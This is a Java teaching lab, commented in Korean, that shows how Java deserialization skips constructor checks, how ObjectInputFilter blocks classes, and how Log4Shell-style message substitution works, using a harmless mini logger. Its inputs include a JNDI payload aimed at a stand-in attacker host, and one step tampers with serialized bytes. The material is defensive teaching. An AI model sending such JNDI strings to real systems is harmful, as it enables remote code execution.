import java.io.*;
import java.util.*;
import java.util.function.Function;
import java.util.regex.*;

/**
 * 24-03 역직렬화 취약점과 Log4Shell — 실습 (공격 도구나 가젯 체인 없이, 이 파일 안의 무해한 클래스로 '원리'만 봐요)
 *   ① 스트림이 클래스를 고른다: 바이트 속 클래스 이름, 생성자 없이 만들어짐, readObject 훅이 캐스팅보다 먼저 실행
 *   ② 바이트를 고치면 생성자 검사가 무력해진다(클래스 vs 레코드)
 *   ③ ObjectInputFilter(JEP 290): 허용 목록·깊이·배열 길이, JVM 전체 필터(jdk.serialFilter)
 *   ④ 로그 속 치환 문법이 사용자 입력에 적용되면(Log4Shell의 원리를 흉내 낸 미니 로거, 시스템 속성만 조회)
 * 실행: java -Dstdout.encoding=UTF-8 DeserLab.java
 */
public class DeserLab {
    /** 생성자에서 lo <= hi를 검사하는 평범한 클래스 */
    static final class Range implements Serializable {
        private static final long serialVersionUID = 1L;
        final int lo, hi;
        Range(int lo, int hi) { if (lo > hi) throw new IllegalArgumentException("lo > hi"); this.lo = lo; this.hi = hi; System.out.println("    (Range 생성자 실행)"); }
        public String toString() { return "Range[" + lo + ".." + hi + "]"; }
    }

    /** 같은 검사를 가진 레코드 — 역직렬화도 정식 생성자를 거쳐요 */
    record RangeRecord(int lo, int hi) implements Serializable {
        RangeRecord { if (lo > hi) throw new IllegalArgumentException("lo > hi"); }
    }

    /** readObject 훅이 있는 무해한 클래스: 읽히는 순간 한 줄을 찍어요 */
    static final class AuditNote implements Serializable {
        private static final long serialVersionUID = 1L;
        final String text;
        AuditNote(String text) { this.text = text; }
        private void readObject(ObjectInputStream in) throws IOException, ClassNotFoundException {
            in.defaultReadObject();
            System.out.println("    [AuditNote.readObject 실행됨 — 읽는 쪽 코드는 아직 아무것도 하지 않았어요] text=" + text);
        }
    }

    public static void main(String[] args) throws Exception {
        if (args.length > 0 && args[0].equals("child")) { child(); return; }
        streamPicksClass();
        tamper();
        filters();
        log4shell();
    }

    static byte[] ser(Object o) throws IOException {
        ByteArrayOutputStream b = new ByteArrayOutputStream();
        try (ObjectOutputStream out = new ObjectOutputStream(b)) { out.writeObject(o); }
        return b.toByteArray();
    }

    static Object de(byte[] bytes, ObjectInputFilter filter) throws Exception {
        try (ObjectInputStream in = new ObjectInputStream(new ByteArrayInputStream(bytes))) {
            if (filter != null) in.setObjectInputFilter(filter);
            return in.readObject();
        }
    }

    // ① ------------------------------------------------------------------
    static void streamPicksClass() throws Exception {
        System.out.println("① 스트림이 클래스를 고른다");
        byte[] b = ser(new AuditNote("안녕"));
        System.out.println("  직렬화한 바이트 " + b.length + "개, 앞부분: " + HexFormat.ofDelimiter(" ").formatHex(b, 0, 8) + " … 안에 클래스 이름 \"" + findClassName(b) + "\"이 글자로 들어 있음");
        System.out.println("  받는 쪽이 String을 기대하고 (String) in.readObject() 하면:");
        try { String s = (String) de(b, null); System.out.println("    " + s); }
        catch (ClassCastException e) { System.out.println("    → 그다음에야 ClassCastException: " + e.getMessage().replaceAll(" \\(.*", "")); }
        System.out.println("  Range를 읽을 때 생성자가 불리나?");
        byte[] r = ser(new Range(1, 5));
        System.out.println("    읽은 값 " + de(r, null) + "  ← 위에 '(Range 생성자 실행)'은 만들 때 한 번뿐, 읽을 때는 없음");
    }

    static String findClassName(byte[] b) {
        Matcher m = Pattern.compile("DeserLab\\$\\w+").matcher(new String(b, java.nio.charset.StandardCharsets.ISO_8859_1));
        return m.find() ? m.group() : "?";
    }

    // ② ------------------------------------------------------------------
    static void tamper() throws Exception {
        System.out.println("\n② 바이트 하나를 고치면 — lo=1, hi=5를 직렬화한 뒤 lo 자리의 01을 09로");
        for (Object o : List.of(new Range(1, 5), new RangeRecord(1, 5))) {
            byte[] b = ser(o);
            int at = indexOf(b, new byte[] { 0, 0, 0, 5, 0, 0, 0, 1 });   // 기본형 필드는 이름순(hi, lo)으로 적혀요
            if (at < 0) throw new IllegalStateException("값을 못 찾음");
            b[at + 7] = 9;
            try { System.out.printf("  %-11s → 읽힘: %s  ← 생성자 검사(lo <= hi)를 건너뜀%n", o.getClass().getSimpleName(), de(b, null)); }
            catch (InvalidObjectException e) { System.out.printf("  %-11s → %s: %s  ← 레코드는 정식 생성자를 거쳐 검사됨%n", o.getClass().getSimpleName(), e.getClass().getSimpleName(), e.getMessage()); }
        }
    }

    static int indexOf(byte[] hay, byte[] needle) {
        outer:
        for (int i = 0; i + needle.length <= hay.length; i++) { for (int j = 0; j < needle.length; j++) if (hay[i + j] != needle[j]) continue outer; return i; }
        return -1;
    }

    // ③ ------------------------------------------------------------------
    static void filters() throws Exception {
        System.out.println("\n③ ObjectInputFilter — 읽기 전에 거르기");
        byte[] note = ser(new AuditNote("필터 시험")), list = ser(new ArrayList<>(List.of("a", "b")));
        ObjectInputFilter allowJdkOnly = ObjectInputFilter.Config.createFilter("java.base/*;!*");
        for (Object[] c : new Object[][] { { "ArrayList<String>", list }, { "AuditNote", note } }) {
            try { System.out.printf("  허용 목록 \"java.base/*;!*\"로 %-17s → 읽힘: %s%n", c[0], de((byte[]) c[1], allowJdkOnly)); }
            catch (InvalidClassException e) { System.out.printf("  허용 목록 \"java.base/*;!*\"로 %-17s → %s: %s  (readObject 훅은 실행 안 됨)%n", c[0], e.getClass().getSimpleName(), e.getMessage()); }
        }
        List<String> seen = new ArrayList<>();
        ObjectInputFilter spy = info -> { seen.add((info.serialClass() == null ? "(참조·크기 확인)" : info.serialClass().getSimpleName()) + " 깊이 " + info.depth() + " 참조 " + info.references() + (info.arrayLength() >= 0 ? " 배열 " + info.arrayLength() : "")); return ObjectInputFilter.Status.UNDECIDED; };
        de(list, spy);
        System.out.println("  필터가 받는 질문(ArrayList 하나 읽을 때): " + seen);
        Object deep = new ArrayList<>();
        for (int i = 0; i < 50; i++) deep = new ArrayList<>(List.of(deep));
        ObjectInputFilter limits = ObjectInputFilter.Config.createFilter("maxdepth=20;maxarray=1000;maxbytes=100000");
        for (Object[] c : new Object[][] { { "50겹 중첩 리스트", deep }, { "byte[5000]", new byte[5000] }, { "byte[500]", new byte[500] } }) {
            try { Object o = de(ser(c[1]), limits); System.out.printf("  한도 \"maxdepth=20;maxarray=1000;maxbytes=100000\"로 %-12s → 읽힘(%s)%n", c[0], o.getClass().getSimpleName()); }
            catch (InvalidClassException e) { System.out.printf("  한도 \"maxdepth=20;maxarray=1000;maxbytes=100000\"로 %-12s → %s%n", c[0], e.getMessage()); }
        }
        System.out.println("  JVM 전체 필터 -Djdk.serialFilter=\"java.base/*;!*\" 로 띄운 자식 JVM:");
        ProcessBuilder pb = new ProcessBuilder(ProcessHandle.current().info().command().orElse("java"), "-Djdk.serialFilter=java.base/*;!*", "-Dstdout.encoding=UTF-8",
                new File("DeserLab.java").getAbsolutePath(), "child").redirectErrorStream(true);
        pb.environment().remove("JAVA_TOOL_OPTIONS");
        Process p = pb.start();
        new String(p.getInputStream().readAllBytes(), java.nio.charset.StandardCharsets.UTF_8).lines().forEach(l -> System.out.println("  " + l));
        p.waitFor();
    }

    static void child() throws Exception {
        System.out.println("  JVM 전체 필터: " + ObjectInputFilter.Config.getSerialFilter());
        try { de(ser(new AuditNote("자식 JVM")), null); System.out.println("  AuditNote 읽힘"); }
        catch (InvalidClassException e) { System.out.println("  필터를 따로 안 걸어도 AuditNote → " + e.getMessage()); }
        System.out.println("  String → " + de(ser("문자열은 허용"), null));
    }

    // ④ ------------------------------------------------------------------
    /** Log4j 2.14 이하의 '메시지 안 ${…} 치환'을 흉내 낸 아주 작은 로거. 조회는 시스템 속성(sys:)과 대문자(upper:)만, jndi:는 흉내만 내고 아무 데도 연결하지 않아요. */
    static final class MiniLogger {
        final boolean lookupsInMessages;
        MiniLogger(boolean lookupsInMessages) { this.lookupsInMessages = lookupsInMessages; }

        void info(String pattern, Object... args) {
            String msg = pattern;
            for (Object a : args) msg = msg.replaceFirst("\\{}", Matcher.quoteReplacement(String.valueOf(a)));   // 매개변수 채우기
            if (lookupsInMessages) msg = substitute(msg);                                                    // 완성된 메시지 전체에 ${…} 치환
            System.out.println("    [로그] " + msg);
        }

        static final Pattern LOOKUP = Pattern.compile("\\$\\{(\\w+):([^${}]*)}");
        static final Map<String, Function<String, String>> LOOKUPS = Map.of(
                "sys", System::getProperty,
                "upper", s -> s.toUpperCase(),
                "jndi", s -> "(여기서 진짜 Log4j 2.14 이하는 '" + s + "'로 JNDI 조회를 시도 — 이 실습 로거는 연결하지 않음)");

        static String substitute(String s) {
            for (int i = 0; i < 10; i++) {                                                                   // 안쪽부터 풀기(중첩 허용)
                Matcher m = LOOKUP.matcher(s);
                if (!m.find()) return s;
                Function<String, String> f = LOOKUPS.get(m.group(1));
                s = s.substring(0, m.start()) + (f == null ? m.group() : String.valueOf(f.apply(m.group(2)))) + s.substring(m.end());
            }
            return s;
        }
    }

    static void log4shell() {
        System.out.println("\n④ 로그 한 줄이 명령이 될 때 — 로그인 실패 시 사용자가 입력한 이름을 로그로 남겨요");
        List<String> inputs = List.of("kim", "${sys:java.version}", "${sys:user.dir}", "${upper:${sys:os.name}}", "${jndi:ldap://attacker.example/a}");
        for (boolean vulnerable : new boolean[] { true, false }) {
            System.out.println(vulnerable ? "  메시지에도 치환을 적용하는 로거(2.14 이하의 동작을 흉내):" : "  매개변수는 글자 그대로 남기는 로거(고친 동작):");
            MiniLogger log = new MiniLogger(vulnerable);
            for (String name : inputs) log.info("로그인 실패: 사용자 이름={}", name);
        }
    }
}
